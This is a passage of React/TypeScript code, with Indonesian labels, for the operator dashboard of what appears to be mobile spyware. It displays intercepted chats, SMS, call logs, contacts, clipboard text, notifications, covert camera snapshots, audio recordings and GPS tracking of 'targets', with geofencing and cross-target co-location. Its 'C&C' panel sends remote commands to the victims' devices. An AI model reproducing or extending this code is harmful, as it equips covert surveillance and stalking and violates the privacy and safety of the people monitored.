                ) : (
                  <p className="text-xs text-slate-500">
                    Pilih salah satu target terlebih dahulu untuk melanjutkan.
                  </p>
                )}

                <button
                  type="button"
                  disabled={!selectedPreviewTarget}
                  onClick={() => {
                    if (selectedPreviewTarget) {
                      enterTargetDashboard(selectedPreviewTarget);
                    }
                  }}
                  className="shrink-0 px-5 py-3 rounded-xl bg-amber-500 hover:bg-amber-400 text-slate-950 font-bold text-xs sm:text-sm inline-flex items-center justify-center gap-2 shadow-lg shadow-amber-500/15 transition-all disabled:bg-slate-800 disabled:text-slate-500 disabled:shadow-none disabled:cursor-not-allowed"
                >
                  <span>Masuk ke Dashboard</span>
                  <ArrowRight className="w-4 h-4" />
                </button>
              </div>
            </div>
          </div>
        </main>
      </div>
    );
  }

  // =========================================================================
  // STAGE 2: DASHBOARD DENGAN LAYOUT TOPBAR (100% LIVE API)
  // =========================================================================
  const deviceQ = deviceSearch.trim().toLowerCase();

  return (
    <div className="min-h-screen bg-slate-50 text-slate-900 flex flex-col">
      {settingsModal}
      {threadModal}

      <header className="bg-slate-900 text-white border-b border-slate-800 sticky top-0 z-30 shadow-md">
        <div className="max-w-7xl mx-auto px-4 md:px-6 py-3 flex flex-col lg:flex-row lg:items-center justify-between gap-3">
          <div className="flex items-center gap-3">
            <div className="w-10 h-10 rounded-xl bg-amber-500 text-slate-950 font-extrabold flex items-center justify-center text-sm shrink-0">
              {(selectedTarget?.name ?? selectedUser)
                .split(" ")
                .map((w) => w[0])
                .slice(0, 2)
                .join("")
                .toUpperCase()}
            </div>
            <div className="min-w-0">
              <div className="flex flex-wrap items-center gap-2">
                <span className="text-sm font-bold text-white truncate">
                  {selectedTarget?.name ?? selectedUser}
                </span>
                <span className="text-[11px] font-mono text-amber-300">({selectedUser})</span>
                <span
                  className={`px-2 py-0.5 rounded font-mono text-[10px] font-bold ${
                    selectedTarget?.appState === "FOREGROUND"
                      ? "bg-emerald-500/20 text-emerald-300"
                      : "bg-slate-800 text-slate-300"
                  }`}
                >
                  {selectedTarget?.appState ?? "ACTIVE"}
                </span>
              </div>
              <div className="flex flex-wrap items-center gap-x-3 gap-y-0.5 text-[11px] font-mono text-slate-300">
                <span>{selectedTarget?.model ?? "-"}</span>
                <span>•</span>
                <span>{selectedTarget?.phoneNumber ?? "-"}</span>
                <span>•</span>
                <span>
                  {selectedTarget?.locationLabel ?? "-"} (
                  {selectedTarget?.battery !== undefined ? `${selectedTarget.battery}%` : "-"})
                </span>
              </div>
            </div>
          </div>

          <div className="flex flex-wrap items-center gap-2">
            <button
              type="button"
              onClick={() => {
                setSelectedUser(null);
                setStatusBanner(null);
              }}
              className="px-3 py-1.5 rounded-lg bg-slate-800 hover:bg-slate-700 text-slate-200 text-xs font-semibold border border-slate-700 flex items-center gap-1.5"
            >
              <ArrowLeft className="w-3.5 h-3.5" /> Ganti Target
            </button>
            <button
              type="button"
              onClick={() => setSettingsOpen(true)}
              className="px-3 py-1.5 rounded-lg bg-slate-800 hover:bg-slate-700 text-slate-200 text-xs font-semibold border border-slate-700 flex items-center gap-1.5"
            >
              <Settings className="w-3.5 h-3.5 text-emerald-400" />
              Pengaturan
            </button>
            <button
              type="button"
              onClick={loadData}
              disabled={loading}
              className="px-3 py-1.5 rounded-lg bg-amber-500 hover:bg-amber-400 text-slate-950 text-xs font-bold flex items-center gap-1.5 disabled:opacity-50"
            >
              <RefreshCw className={`w-3.5 h-3.5 ${loading ? "animate-spin" : ""}`} />
              Refresh
            </button>
          </div>
        </div>

        <div className="bg-slate-950/60 border-t border-slate-800">
          <nav className="max-w-7xl mx-auto px-4 md:px-6 flex items-center gap-1 overflow-x-auto">
            {navTabs.map((tab) => (
              <button
                key={tab.id}
                type="button"
                onClick={() => setActiveTab(tab.id)}
                className={`px-4 py-2.5 text-xs font-semibold flex items-center gap-2 border-b-2 transition-colors whitespace-nowrap ${
                  activeTab === tab.id
                    ? "border-amber-400 text-amber-300 bg-slate-900/60"
                    : "border-transparent text-slate-400 hover:text-slate-200"
                }`}
              >
                {tab.icon}
                <span>{tab.label}</span>
              </button>
            ))}
          </nav>
        </div>
      </header>

      <main className="flex-1 p-4 md:p-6 max-w-7xl w-full mx-auto space-y-6">
        {statusBanner && (
          <div
            className={`p-3.5 rounded-xl border text-xs flex items-center gap-2 ${
              statusBanner.type === "ok"
                ? "bg-emerald-50 border-emerald-200 text-emerald-800"
                : "bg-rose-50 border-rose-200 text-rose-800"
            }`}
          >
            {statusBanner.type === "ok" ? (
              <CheckCircle2 className="w-4 h-4 shrink-0" />
            ) : (
              <AlertCircle className="w-4 h-4 shrink-0" />
            )}
            <span>{statusBanner.text}</span>
          </div>
        )}

        {/* TAB 1: LIVE FEED */}
        {activeTab === "feed" && (
          <div className="space-y-6">
            <div className="grid grid-cols-1 sm:grid-cols-3 gap-4">
              <div className="bg-white rounded-xl border border-slate-200 p-4 shadow-sm">
                <p className="text-xs text-slate-500 font-semibold uppercase">Total Log Target</p>
                <p className="text-2xl font-bold mt-1">{filteredLogs.length}</p>
              </div>
              <div className="bg-white rounded-xl border border-slate-200 p-4 shadow-sm">
                <p className="text-xs text-slate-500 font-semibold uppercase">Pesan Chat</p>
                <p className="text-2xl font-bold mt-1">{chatLogs.length}</p>
              </div>
              <div className="bg-white rounded-xl border border-slate-200 p-4 shadow-sm">
                <p className="text-xs text-slate-500 font-semibold uppercase">Media Terekam</p>
                <p className="text-2xl font-bold mt-1">{mediaLogs.length}</p>
              </div>
            </div>

            <div className="bg-white rounded-xl border border-slate-200 shadow-sm overflow-hidden">
              <div className="px-5 py-3.5 border-b border-slate-200 flex flex-wrap items-center justify-between gap-3">
                <div className="flex flex-wrap items-center gap-2">
                  <div className="relative">
                    <Search className="w-3.5 h-3.5 text-slate-400 absolute left-3 top-1/2 -translate-y-1/2" />
                    <input
                      type="text"
                      value={feedSearch}
                      onChange={(e) => {
                        setFeedSearch(e.target.value);
                        setFeedPage(1);
                      }}
                      placeholder="Cari log..."
                      className="pl-8 pr-3 py-1.5 rounded-lg border border-slate-200 text-xs w-48 bg-white"
                    />
                  </div>
                  <select
                    value={eventFilter}
                    onChange={(e) => {
                      setEventFilter(e.target.value as TelemetryEventType | "ALL");
                      setFeedPage(1);
                    }}
                    className="px-2.5 py-1.5 rounded-lg border border-slate-200 text-xs bg-white"
                  >
                    <option value="ALL">Semua Tipe Event</option>
                    {[
                      "CHAT",
                      "HEARTBEAT",
                      "LIFECYCLE",
                      "CLIPBOARD",
                      "CONTACTS",
                      "INSTALLED_APPS",
                      "CALL_LOGS",
                      "SMS_INBOX",
                      "SIM_INFO",
                      "WIFI_INFO",
                      "GEOFENCE",
                      "SECURITY_ALERT",
                      "NOTIFICATION_INTERCEPTION",
                      "SNAPSHOT",
                      "AUDIO",
                    ].map((t) => (
                      <option key={t} value={t}>
                        {t}
                      </option>
                    ))}
                  </select>
                  <select
                    value={feedPageSize}
                    onChange={(e) => {
                      setFeedPageSize(Number(e.target.value));
                      setFeedPage(1);
                    }}
                    className="px-2.5 py-1.5 rounded-lg border border-slate-200 text-xs bg-white"
                  >
                    <option value={10}>10 / hal</option>
                    <option value={25}>25 / hal</option>
                    <option value={50}>50 / hal</option>
                  </select>
                </div>

                <div className="flex items-center gap-2">
                  <button
                    type="button"
                    onClick={() =>
                      triggerFileDownload(
                        `telemetry-${selectedUser}.csv`,
                        buildLogsCsv(filteredLogs),
                        "text/csv;charset=utf-8"
                      )
                    }
                    className="px-2.5 py-1.5 rounded-lg border border-slate-200 hover:bg-slate-50 text-xs font-semibold flex items-center gap-1"
                  >
                    <Download className="w-3.5 h-3.5" /> CSV
                  </button>
                  <button
                    type="button"
                    onClick={() =>
                      triggerFileDownload(
                        `telemetry-${selectedUser}.json`,
                        JSON.stringify(filteredLogs, null, 2),
                        "application/json"
                      )
                    }
                    className="px-2.5 py-1.5 rounded-lg border border-slate-200 hover:bg-slate-50 text-xs font-semibold flex items-center gap-1"
                  >
                    <Download className="w-3.5 h-3.5" /> JSON
                  </button>
                  <button
                    type="button"
                    onClick={handleExportManifest}
                    className="px-2.5 py-1.5 rounded-lg bg-slate-900 hover:bg-slate-800 text-white text-xs font-semibold flex items-center gap-1"
                    title="Ekspor bukti dengan hash kriptografis SHA-256"
                  >
                    <ShieldCheck className="w-3.5 h-3.5 text-emerald-400" /> SHA-256 Manifest
                  </button>
                </div>
              </div>

              <div className="divide-y divide-slate-100">
                {paginatedFeedLogs.length === 0 ? (
                  <div className="p-8 text-center text-sm text-slate-500">
                    Belum ada log untuk filter ini.
                  </div>
                ) : (
                  paginatedFeedLogs.map((log) => (
                    <div key={log.id} className="p-4 space-y-1.5">
                      <div className="flex flex-wrap items-center justify-between gap-2 text-xs">
                        <div className="flex flex-wrap items-center gap-2">
                          <span className="px-2 py-0.5 rounded bg-slate-900 text-amber-300 font-mono font-bold text-[11px]">
                            {log.type}
                          </span>
                          <span className="font-bold text-slate-900">
                            {log.user_name ?? log.user_id}
                          </span>
                        </div>
                        <span className="font-mono text-[11px] text-slate-400">
                          {new Date(log.timestamp).toISOString()}
                        </span>
                      </div>

                      {log.message && (
                        <p className="text-sm text-slate-800 bg-slate-50 p-2.5 rounded-lg border border-slate-100">
                          {log.message}
                        </p>
                      )}
                      {log.state && (
                        <p className="text-xs font-mono text-indigo-700">
                          App State: <strong>{log.state}</strong>
                        </p>
                      )}
                      {log.clipboardText && (
                        <p className="text-xs font-mono bg-amber-50 text-amber-900 p-2 rounded border border-amber-200">
                          Clipboard: {log.clipboardText}
                        </p>
                      )}
                      {log.notification && (
                        <p className="text-xs bg-indigo-50 text-indigo-900 p-2.5 rounded-lg border border-indigo-200">
                          <strong>[{log.notification.appName ?? "Notif"}]</strong>{" "}
                          {log.notification.title}: {log.notification.text}
                        </p>
                      )}
                      {log.geofence && (
                        <p className="text-xs font-mono bg-emerald-50 text-emerald-900 p-2 rounded border border-emerald-200">
                          Geofence: {log.geofence.zoneName ?? "-"} • Status:{" "}
                          <strong>{log.geofence.status ?? "-"}</strong> (
                          {log.geofence.distanceKm ?? 0} km)
                        </p>
                      )}
                      {log.securityAlert && (
                        <p className="text-xs font-mono bg-rose-50 text-rose-900 p-2 rounded border border-rose-200">
                          Security Alert ({log.securityAlert.alertType ?? "CHECK"}):{" "}
                          {log.securityAlert.details ?? "-"}
                        </p>
                      )}
                      {log.deviceInfo && (
                        <p className="text-[11px] font-mono text-slate-500">
                          {log.deviceInfo.model ?? "-"} • {log.deviceInfo.phoneNumber ?? "-"} • Bat:{" "}
                          {log.deviceInfo.batteryLevel ?? "-"}% •{" "}
                          {log.location
                            ? `${log.location.label ?? ""} (${log.location.latitude.toFixed(4)}, ${log.location.longitude.toFixed(4)})`
                            : "No GPS"}
                        </p>
                      )}
                    </div>
                  ))
                )}
              </div>

              {filteredLogs.length > 0 && (
                <div className="px-5 py-3 border-t border-slate-200 flex items-center justify-between text-xs text-slate-600 bg-slate-50">
                  <span>
                    Halaman {safeFeedPage} dari {totalFeedPages} ({filteredLogs.length} log)
                  </span>
                  <div className="flex items-center gap-2">
                    <button
                      type="button"
                      disabled={safeFeedPage <= 1}
                      onClick={() => setFeedPage((p) => Math.max(1, p - 1))}
                      className="px-2.5 py-1 rounded-lg border border-slate-200 bg-white disabled:opacity-40 flex items-center gap-1"
                    >
                      <ChevronLeft className="w-3.5 h-3.5" /> Prev
                    </button>
                    <button
                      type="button"
                      disabled={safeFeedPage >= totalFeedPages}
                      onClick={() => setFeedPage((p) => Math.min(totalFeedPages, p + 1))}
                      className="px-2.5 py-1 rounded-lg border border-slate-200 bg-white disabled:opacity-40 flex items-center gap-1"
                    >
                      Next <ChevronRight className="w-3.5 h-3.5" />
                    </button>
                  </div>
                </div>
              )}
            </div>
          </div>
        )}

        {/* TAB 2: CHAT & MAP */}
        {activeTab === "chat_map" && (
          <div className="space-y-6">
            <div className="grid grid-cols-1 lg:grid-cols-2 gap-4">
              <div className="bg-white rounded-xl border border-slate-200 p-4 shadow-sm space-y-3">
                <div className="flex items-center justify-between">
                  <span className="text-xs font-bold text-slate-900 flex items-center gap-1.5">
                    <MapPin className="w-4 h-4 text-rose-600" /> Geofence Watch Zone (
                    {geofenceHits.length} titik di dalam zona)
                  </span>
                  <label className="flex items-center gap-1.5 text-xs font-semibold text-slate-600 cursor-pointer">
                    <input
                      type="checkbox"
                      checked={watchZoneEnabled}
                      onChange={(e) => setWatchZoneEnabled(e.target.checked)}
                    />
                    Aktif
                  </label>
                </div>
                <div className="flex flex-wrap items-center gap-2 text-xs">
                  <select
                    value={watchZone.name}
                    onChange={(e) => {
                      const presets: Record<string, { lat: number; lng: number }> = {
                        "Zona Pantau Jakarta Pusat": { lat: -6.2088, lng: 106.8456 },
                        "Zona Pantau Bandung": { lat: -6.9175, lng: 107.6191 },
                        "Zona Pantau Surabaya": { lat: -7.2575, lng: 112.7521 },
                        "Zona Pantau Yogyakarta": { lat: -7.7956, lng: 110.3695 },
                      };
                      const p = presets[e.target.value];
                      if (p) {
                        setWatchZone((prev) => ({
                          ...prev,
                          name: e.target.value,
                          latitude: p.lat,
                          longitude: p.lng,
                        }));
                      }
                    }}
                    className="px-2.5 py-1.5 rounded-lg border border-slate-200 bg-white"
                  >
                    <option value="Zona Pantau Jakarta Pusat">Jakarta Pusat</option>
                    <option value="Zona Pantau Bandung">Bandung</option>
                    <option value="Zona Pantau Surabaya">Surabaya</option>
                    <option value="Zona Pantau Yogyakarta">Yogyakarta</option>
                  </select>
                  <div className="flex items-center gap-1.5">
                    <span className="text-slate-500">Radius (km):</span>
                    <input
                      type="number"
                      min={1}
                      max={100}
                      value={watchZone.radiusKm}
                      onChange={(e) =>
                        setWatchZone((prev) => ({
                          ...prev,
                          radiusKm: Math.max(1, Number(e.target.value)),
                        }))
                      }
                      className="w-16 px-2 py-1 rounded-lg border border-slate-200 font-mono"
                    />
                  </div>
                </div>
              </div>

              <div className="bg-white rounded-xl border border-slate-200 p-4 shadow-sm space-y-2">
                <div className="flex items-center justify-between">
                  <span className="text-xs font-bold text-slate-900 flex items-center gap-1.5">
                    <Users className="w-4 h-4 text-amber-600" /> Co-Location Lintas Target (≤ 20km,
                    ≤ 2 jam)
                  </span>
                  <span className="text-xs font-mono font-bold text-amber-700">
                    {coLocationMatches.length} deteksi
                  </span>
                </div>
                {coLocationMatches.length === 0 ? (
                  <p className="text-xs text-slate-500">
                    Tidak ada target lain yang terdeteksi berdekatan dengan {selectedUser}.
                  </p>
                ) : (
                  <div className="space-y-1.5 max-h-20 overflow-y-auto">
                    {coLocationMatches.map((m, idx) => (
                      <div
                        key={idx}
                        className="px-2.5 py-1.5 rounded-lg bg-amber-50 border border-amber-200 text-[11px] font-mono text-amber-900"
                      >
                        Berdekatan dengan <strong>{m.otherUserName}</strong> ({m.otherUserId}) •
                        jarak {m.distanceKm} km • selisih {m.timeDiffMinutes} mnt ({m.locationLabel}
                        )
                      </div>
                    ))}
                  </div>
                )}
              </div>
            </div>

            <TelemetryMap logs={targetAllLogs} watchZone={watchZoneEnabled ? watchZone : null} />

            {liveThreads.length > 0 && (
              <div className="bg-white rounded-xl border border-slate-200 p-4 shadow-sm space-y-2.5">
                <h3 className="text-xs font-bold text-slate-900 flex items-center gap-1.5">
                  <MessageSquare className="w-4 h-4 text-indigo-600" /> Thread Chat Aktif
                </h3>
                <div className="flex flex-wrap gap-2">
                  {liveThreads.map((th) => (
                    <button
                      key={th.id}
                      type="button"
                      onClick={() => openChatThread(th.id)}
                      className="px-3 py-2 rounded-xl bg-indigo-50 hover:bg-indigo-100 border border-indigo-200 text-left text-xs space-y-0.5"
                    >
                      <div className="font-bold text-indigo-900">{th.id}</div>
                      <div className="text-[11px] text-indigo-700 truncate max-w-xs">
                        {th.lastMessage}
                      </div>
                    </button>
                  ))}
                </div>
              </div>
            )}

            <div className="bg-white rounded-xl border border-slate-200 shadow-sm overflow-hidden">
              <div className="px-5 py-3.5 border-b border-slate-200 flex items-center gap-2">
                <MessageSquare className="w-4 h-4 text-indigo-600" />
                <h2 className="text-sm font-bold">Riwayat Percakapan & Lokasi</h2>
              </div>
              <div className="divide-y divide-slate-100">
                {chatLogs.length === 0 ? (
                  <div className="p-8 text-center text-sm text-slate-500">
                    Tidak ada pesan chat untuk target ini.
                  </div>
                ) : (
                  chatLogs.map((c) => (
                    <div key={c.id} className="p-4 space-y-2">
                      <div className="flex flex-wrap items-center justify-between gap-2 text-xs">
                        <span className="font-bold text-slate-900">
                          {c.user_name ?? c.sender_id} → {c.receiver_id ?? "-"}
                        </span>
                        <div className="flex items-center gap-2">
                          {c.chat_id && (
                            <button
                              type="button"
                              onClick={() => openChatThread(c.chat_id!)}
                              className="px-2.5 py-1 rounded-lg bg-indigo-50 hover:bg-indigo-100 text-indigo-700 font-semibold text-[11px]"
                            >
                              Lihat Thread ({c.chat_id})
                            </button>
                          )}
                          <span className="font-mono text-[11px] text-slate-400">
                            {c.timestamp}
                          </span>
                        </div>
                      </div>
                      <p className="text-sm text-slate-800 bg-slate-50 p-3 rounded-lg border border-slate-100">
                        {c.message}
                      </p>
                      <div className="flex flex-wrap items-center gap-4 text-[11px] font-mono text-slate-600">
                        {c.deviceInfo?.phoneNumber && (
                          <span className="flex items-center gap-1">
                            <Phone className="w-3 h-3 text-emerald-600" />
                            {c.deviceInfo.phoneNumber}
                          </span>
                        )}
                        {c.deviceInfo?.model && (
                          <span className="flex items-center gap-1">
                            <Smartphone className="w-3 h-3 text-indigo-600" />
                            {c.deviceInfo.model}
                          </span>
                        )}
                        {c.location && (
                          <span className="flex items-center gap-1 text-amber-700 font-semibold">
                            <MapPin className="w-3 h-3 text-amber-600" />
                            {c.location.label ?? "GPS"} ({c.location.latitude.toFixed(4)},{" "}
                            {c.location.longitude.toFixed(4)})
                          </span>
                        )}
                      </div>
                    </div>
                  ))
                )}
              </div>
            </div>
          </div>
        )}

        {/* TAB 3: MEDIA VIEWER */}
        {activeTab === "media" && (
          <div className="grid grid-cols-1 md:grid-cols-2 gap-6">
            {mediaLogs.length === 0 ? (
              <div className="col-span-full bg-white rounded-xl border border-slate-200 p-8 text-center text-sm text-slate-500">
                Belum ada media snapshot atau rekaman audio untuk target ini.
              </div>
            ) : (
              mediaLogs.map((m) => (
                <div
                  key={m.id}
                  className="bg-white rounded-xl border border-slate-200 p-5 shadow-sm space-y-3"
                >
                  <div className="flex items-center justify-between text-xs">
                    <span className="font-bold text-slate-900 flex items-center gap-1.5">
                      {m.type === "SNAPSHOT" ? (
                        <Camera className="w-4 h-4 text-amber-600" />
                      ) : (
                        <Mic className="w-4 h-4 text-indigo-600" />
                      )}
                      {m.type} — {m.user_name ?? m.user_id}
                    </span>
                    <span className="font-mono text-slate-400">{m.timestamp}</span>
                  </div>

                  {m.type === "SNAPSHOT" && m.imageUrl && (
                    // eslint-disable-next-line @next/next/no-img-element
                    <img
                      src={resolveMediaUrl(apiBaseUrl, m.imageUrl)}
                      alt={`Snapshot ${m.user_id}`}
                      className="w-full h-56 object-cover rounded-lg border border-slate-200 bg-slate-900"
                    />
                  )}

                  {m.type === "AUDIO" && m.audioUrl && (
                    <div className="p-3 rounded-lg bg-slate-50 border border-slate-200 space-y-2">
                      <p className="text-xs font-mono text-slate-600 truncate">
                        File: {m.audioUrl.split("/").pop() ?? "Rekaman Audio"}
                      </p>
                      <audio
                        controls
                        className="w-full"
                        src={resolveMediaUrl(apiBaseUrl, m.audioUrl)}
                      />
                    </div>
                  )}
                </div>
              ))
            )}
          </div>
        )}

        {/* TAB 4: DEVICE DATA */}
        {activeTab === "device" && (
          <div className="space-y-4">
            <div className="flex flex-wrap items-center justify-between gap-3">
              <div className="flex flex-wrap gap-2">
                {(
                  [
                    { id: "contacts", label: "Kontak", icon: <Users className="w-3.5 h-3.5" /> },
                    {
                      id: "apps",
                      label: "Aplikasi Terinstal",
                      icon: <HardDrive className="w-3.5 h-3.5" />,
                    },
                    {
                      id: "calls",
                      label: "Call Logs",
                      icon: <PhoneCall className="w-3.5 h-3.5" />,
                    },
                    {
                      id: "sms",
                      label: "SMS Inbox",
                      icon: <MessageSquare className="w-3.5 h-3.5" />,
                    },
                    {
                      id: "clipboard",
                      label: "Clipboard",
                      icon: <Clipboard className="w-3.5 h-3.5" />,
                    },
                    {
                      id: "notifications",
                      label: "Notifikasi",
                      icon: <Bell className="w-3.5 h-3.5" />,
                    },
                    {
                      id: "security",
                      label: "Keamanan & Geofence",
                      icon: <ShieldAlert className="w-3.5 h-3.5" />,
                    },
                    { id: "network", label: "SIM & Wi-Fi", icon: <Wifi className="w-3.5 h-3.5" /> },
                  ] as const
                ).map((t) => (
                  <button
                    key={t.id}
                    type="button"
                    onClick={() => setDeviceSubTab(t.id)}
                    className={`px-3.5 py-2 rounded-xl text-xs font-semibold flex items-center gap-1.5 border ${
                      deviceSubTab === t.id
                        ? "bg-slate-900 text-white border-slate-900"
                        : "bg-white text-slate-700 border-slate-200 hover:bg-slate-50"
                    }`}
                  >
                    {t.icon} {t.label}
                  </button>
                ))}
              </div>

              <div className="relative">
                <Search className="w-3.5 h-3.5 text-slate-400 absolute left-3 top-1/2 -translate-y-1/2" />
                <input
                  type="text"
                  value={deviceSearch}
                  onChange={(e) => setDeviceSearch(e.target.value)}
                  placeholder="Cari data perangkat..."
                  className="pl-8 pr-3 py-2 rounded-xl border border-slate-200 text-xs bg-white w-56"
                />
              </div>
            </div>

            <div className="bg-white rounded-xl border border-slate-200 p-5 shadow-sm">
              {deviceSubTab === "contacts" && (
                <div className="space-y-2">
                  <h3 className="text-sm font-bold mb-3">Buku Kontak Tersinkronisasi</h3>
                  {targetAllLogs
                    .filter((l) => l.type === "CONTACTS" && l.contacts)
                    .flatMap((l) => l.contacts ?? [])
                    .filter(
                      (c) =>
                        !deviceQ ||
                        c.name.toLowerCase().includes(deviceQ) ||
                        c.phone.toLowerCase().includes(deviceQ)
                    )
                    .map((c, idx) => (
                      <div
                        key={idx}
                        className="p-2.5 rounded-lg bg-slate-50 border border-slate-100 flex justify-between text-xs"
                      >
                        <span className="font-semibold">{c.name}</span>
                        <span className="font-mono text-slate-600">{c.phone}</span>
                      </div>
                    ))}
                </div>
              )}

              {deviceSubTab === "apps" && (
                <div className="space-y-2">
                  <h3 className="text-sm font-bold mb-3">Daftar Aplikasi Terinstal</h3>
                  {targetAllLogs
                    .filter((l) => l.type === "INSTALLED_APPS" && l.apps)
                    .flatMap((l) => l.apps ?? [])
                    .filter(
                      (a) =>
                        !deviceQ ||
                        a.appName.toLowerCase().includes(deviceQ) ||
                        a.packageName.toLowerCase().includes(deviceQ)
                    )
                    .map((a, idx) => (
                      <div
                        key={idx}
                        className="p-2.5 rounded-lg bg-slate-50 border border-slate-100 flex justify-between text-xs"
                      >
                        <span className="font-semibold">
                          {a.appName} <span className="text-slate-400">v{a.version}</span>
                        </span>
                        <span className="font-mono text-slate-600">{a.packageName}</span>
                      </div>
                    ))}
                </div>
              )}

              {deviceSubTab === "calls" && (
                <div className="space-y-2">
                  <h3 className="text-sm font-bold mb-3">Riwayat Panggilan</h3>
                  {targetAllLogs
                    .filter((l) => l.type === "CALL_LOGS" && l.callLogs)
                    .flatMap((l) => l.callLogs ?? [])
                    .filter(
                      (c) =>
                        !deviceQ ||
                        (c.name ?? "").toLowerCase().includes(deviceQ) ||
                        c.number.toLowerCase().includes(deviceQ)
                    )
                    .map((c, idx) => (
                      <div
                        key={idx}
                        className="p-2.5 rounded-lg bg-slate-50 border border-slate-100 flex justify-between text-xs"
                      >
                        <span>
                          <strong>{c.name ?? c.number}</strong> ({c.type})
                        </span>
                        <span className="font-mono text-slate-600">
                          {c.durationSec}s • {c.timestamp}
                        </span>
                      </div>
                    ))}
                </div>
              )}

              {deviceSubTab === "sms" && (
                <div className="space-y-2">
                  <h3 className="text-sm font-bold mb-3">Kotak Masuk SMS</h3>
                  {targetAllLogs
                    .filter((l) => l.type === "SMS_INBOX" && l.smsList)
                    .flatMap((l) => l.smsList ?? [])
                    .filter(
                      (s) =>
                        !deviceQ ||
                        s.sender.toLowerCase().includes(deviceQ) ||
                        s.body.toLowerCase().includes(deviceQ)
                    )
                    .map((s, idx) => (
                      <div
                        key={idx}
                        className="p-3 rounded-lg bg-slate-50 border border-slate-100 space-y-1 text-xs"
                      >
                        <div className="flex justify-between font-bold text-slate-800">
                          <span>{s.sender}</span>
                          <span className="font-mono font-normal text-slate-400">
                            {s.timestamp}
                          </span>
                        </div>
                        <p className="text-slate-700">{s.body}</p>
                      </div>
                    ))}
                </div>
              )}

              {deviceSubTab === "clipboard" && (
                <div className="space-y-2">
                  <h3 className="text-sm font-bold mb-3">Log Clipboard</h3>
                  {targetAllLogs
                    .filter(
                      (l) =>
                        l.type === "CLIPBOARD" &&
                        (!deviceQ || (l.clipboardText ?? "").toLowerCase().includes(deviceQ))
                    )
                    .map((l) => (
                      <div
                        key={l.id}
                        className="p-3 rounded-lg bg-amber-50 border border-amber-200 text-xs font-mono text-amber-900"
                      >
                        {l.clipboardText}
                      </div>
                    ))}
                </div>
              )}

              {deviceSubTab === "notifications" && (
                <div className="space-y-2">
                  <h3 className="text-sm font-bold mb-3">
                    Notifikasi Real-Time (`NOTIFICATION_INTERCEPTION`)
                  </h3>
                  {targetAllLogs
                    .filter(
                      (l) =>
                        l.type === "NOTIFICATION_INTERCEPTION" &&
                        l.notification &&
                        (!deviceQ || JSON.stringify(l.notification).toLowerCase().includes(deviceQ))
                    )
                    .map((l) => (
                      <div
                        key={l.id}
                        className="p-3 rounded-lg bg-indigo-50 border border-indigo-200 text-xs space-y-1"
                      >
                        <div className="flex justify-between font-bold text-indigo-950">
                          <span>
                            {l.notification?.appName ?? "App"} — {l.notification?.title}
                          </span>
                          <span className="font-mono font-normal text-indigo-600">
                            {l.timestamp}
                          </span>
                        </div>
                        <p className="text-indigo-900">{l.notification?.text}</p>
                      </div>
                    ))}
                </div>
              )}

              {deviceSubTab === "security" && (
                <div className="space-y-3">
                  <h3 className="text-sm font-bold mb-2">
                    Laporan Keamanan (`SECURITY_ALERT`) & Geofence (`GEOFENCE`)
                  </h3>
                  {targetAllLogs
                    .filter((l) => l.type === "SECURITY_ALERT" || l.type === "GEOFENCE")
                    .map((l) => (
                      <div
                        key={l.id}
                        className="p-3 rounded-lg bg-slate-50 border border-slate-200 text-xs space-y-1"
                      >
                        <div className="flex justify-between font-bold text-slate-900">
                          <span>{l.type}</span>
                          <span className="font-mono font-normal text-slate-500">
                            {l.timestamp}
                          </span>
                        </div>
                        {l.securityAlert && (
                          <p className="font-mono text-rose-800">
                            {l.securityAlert.alertType} • Emulator:{" "}
                            {String(Boolean(l.securityAlert.isEmulator))} • Root:{" "}
                            {String(Boolean(l.securityAlert.isRooted))} •{" "}
                            {l.securityAlert.details ?? ""}
                          </p>
                        )}
                        {l.geofence && (
                          <p className="font-mono text-emerald-800">
                            Zone: {l.geofence.zoneName} • Status: {l.geofence.status} • Jarak:{" "}
                            {l.geofence.distanceKm ?? 0} km
                          </p>
                        )}
                      </div>
                    ))}
                </div>
              )}

              {deviceSubTab === "network" && (
                <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
                  {targetAllLogs
                    .filter((l) => l.type === "SIM_INFO" && l.simInfo)
                    .map((l) => (
                      <div
                        key={l.id}
                        className="p-4 rounded-lg bg-slate-50 border border-slate-200 text-xs space-y-1"
                      >
                        <p className="font-bold text-slate-900">SIM Info</p>
                        <p>
                          Operator: {l.simInfo?.carrier} ({l.simInfo?.countryIso})
                        </p>
                        <p>Nomor: {l.simInfo?.phoneNumber}</p>
                        <p>Status: {l.simInfo?.simState}</p>
                      </div>
                    ))}
                  {targetAllLogs
                    .filter((l) => l.type === "WIFI_INFO" && l.wifiInfo)
                    .map((l) => (
                      <div
                        key={l.id}
                        className="p-4 rounded-lg bg-slate-50 border border-slate-200 text-xs space-y-1"
                      >
                        <p className="font-bold text-slate-900">Wi-Fi Info</p>
                        <p>SSID: {l.wifiInfo?.ssid}</p>
                        <p>BSSID: {l.wifiInfo?.bssid}</p>
                        <p>RSSI: {l.wifiInfo?.rssi} dBm</p>
                      </div>
                    ))}
                </div>
              )}
            </div>
          </div>
        )}

        {/* TAB 5: COMMAND PANEL */}
        {activeTab === "commands" && (
          <div className="space-y-5">
            <div className="bg-white rounded-xl border border-slate-200 p-5 shadow-sm flex flex-wrap items-center justify-between gap-4">
              <div>
                <h2 className="text-sm font-bold text-slate-900">
                  C&C Command Control Panel (Target: {selectedUser})
                </h2>
                <p className="text-xs text-slate-500">
                  Kirim dan antrekan perintah jarak jauh ke perangkat target.
                </p>
              </div>
            </div>

            <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-3 gap-4">
              {ADMIN_COMMANDS.map((cmd) => (
                <div
                  key={cmd.action}
                  className="bg-white rounded-xl border border-slate-200 p-5 shadow-sm flex flex-col justify-between gap-4"
                >
                  <div className="space-y-1">
                    <p className="font-bold text-sm text-slate-900">{cmd.label}</p>
                    <p className="text-[11px] font-mono text-slate-500">{cmd.action}</p>
                    <p className="text-xs text-slate-600">{cmd.description}</p>
                  </div>
                  <button
                    type="button"
                    onClick={() => handleCommand(cmd.action, cmd.dangerous)}
                    className={`w-full py-2.5 rounded-xl text-xs font-bold flex items-center justify-center gap-1.5 ${
                      cmd.dangerous
                        ? "bg-rose-600 hover:bg-rose-700 text-white"
                        : "bg-slate-900 hover:bg-slate-800 text-white"
                    }`}
                  >
                    <Send className="w-3.5 h-3.5" /> Kirim {cmd.label}
                  </button>
                </div>
              ))}
            </div>
          </div>
        )}
      </main>
    </div>
  );
}
